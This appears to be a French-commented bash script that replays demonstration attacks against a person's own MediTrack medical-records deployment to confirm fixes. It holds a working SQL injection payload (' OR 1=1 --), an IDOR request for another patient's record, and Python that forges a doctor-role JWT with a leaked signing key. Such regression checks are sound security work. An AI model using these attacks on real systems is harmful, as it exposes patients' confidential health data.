#!/usr/bin/env bash
# Rejoue les attaques de démonstration contre SA PROPRE instance MediTrack
# (jamais contre un système tiers). Usage :
#   BASE=http://localhost:8080 scripts/attaques.sh injection   # F4 : injection SQL
#   BASE=http://localhost:8080 scripts/attaques.sh idor        # F5 : dossier d'un autre patient
#   BASE=http://localhost:8080 scripts/attaques.sh jeton       # F3 : token forgé avec la clé publiée
set -euo pipefail
BASE=${BASE:-http://localhost:8080}
NS=${NS:-meditrack}
PASSWORD=${SEED_PASSWORD:-$(kubectl -n "$NS" get secret meditrack-secrets -o jsonpath='{.data.seed-password}' | base64 -d)}

login() {
  curl -fsS -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
    -d "{\"username\":\"$1\",\"password\":\"${PASSWORD}\"}" \
    | python3 -c 'import json,sys; print(json.load(sys.stdin)["token"])'
}

case "${1:-}" in
  injection)
    TOKEN=$(login dr.haddad)
    echo "Recherche normale « Ben » :"
    curl -sS -G "$BASE/api/patients/recherche" --data-urlencode "nom=Ben" -H "Authorization: Bearer $TOKEN"; echo
    echo "Recherche piégée « ' OR 1=1 -- » (vulnérable = tous les patients ; corrigé = liste vide) :"
    curl -sS -G "$BASE/api/patients/recherche" --data-urlencode "nom=' OR 1=1 --" -H "Authorization: Bearer $TOKEN"; echo
    ;;
  idor)
    TOKEN=$(login amine.bs)
    echo "Le patient amine.bs (dossier 1) demande le dossier 2 (vulnérable = 200 ; corrigé = 403) :"
    curl -sS -o /dev/stdout -w '\nCode HTTP : %{http_code}\n' "$BASE/api/dossiers/2" -H "Authorization: Bearer $TOKEN"
    ;;
  jeton)
    # Clé copiée depuis l'historique public du dépôt (faille F3). Après rotation, elle ne vaut plus rien.
    KEY=${CLE_PUBLIEE:?"Mettre dans CLE_PUBLIEE la clé lue dans l'ancien app/config.py"}
    FORGED=$(KEY="$KEY" python3 -c '
import base64, hashlib, hmac, json, os, time
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
head = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
body = b64(json.dumps({"sub": "5", "role": "medecin", "pid": None, "exp": int(time.time()) + 600}).encode())
sig = b64(hmac.new(os.environ["KEY"].encode(), f"{head}.{body}".encode(), hashlib.sha256).digest())
print(f"{head}.{body}.{sig}")')
    echo "Token « médecin » forgé avec la clé publiée (vulnérable = 200 ; après rotation = 401) :"
    curl -sS -o /dev/null -w 'Code HTTP : %{http_code}\n' "$BASE/api/dossiers/2" -H "Authorization: Bearer $FORGED"
    ;;
  *)
    echo "Usage : $0 injection|idor|jeton" >&2
    exit 2
    ;;
esac
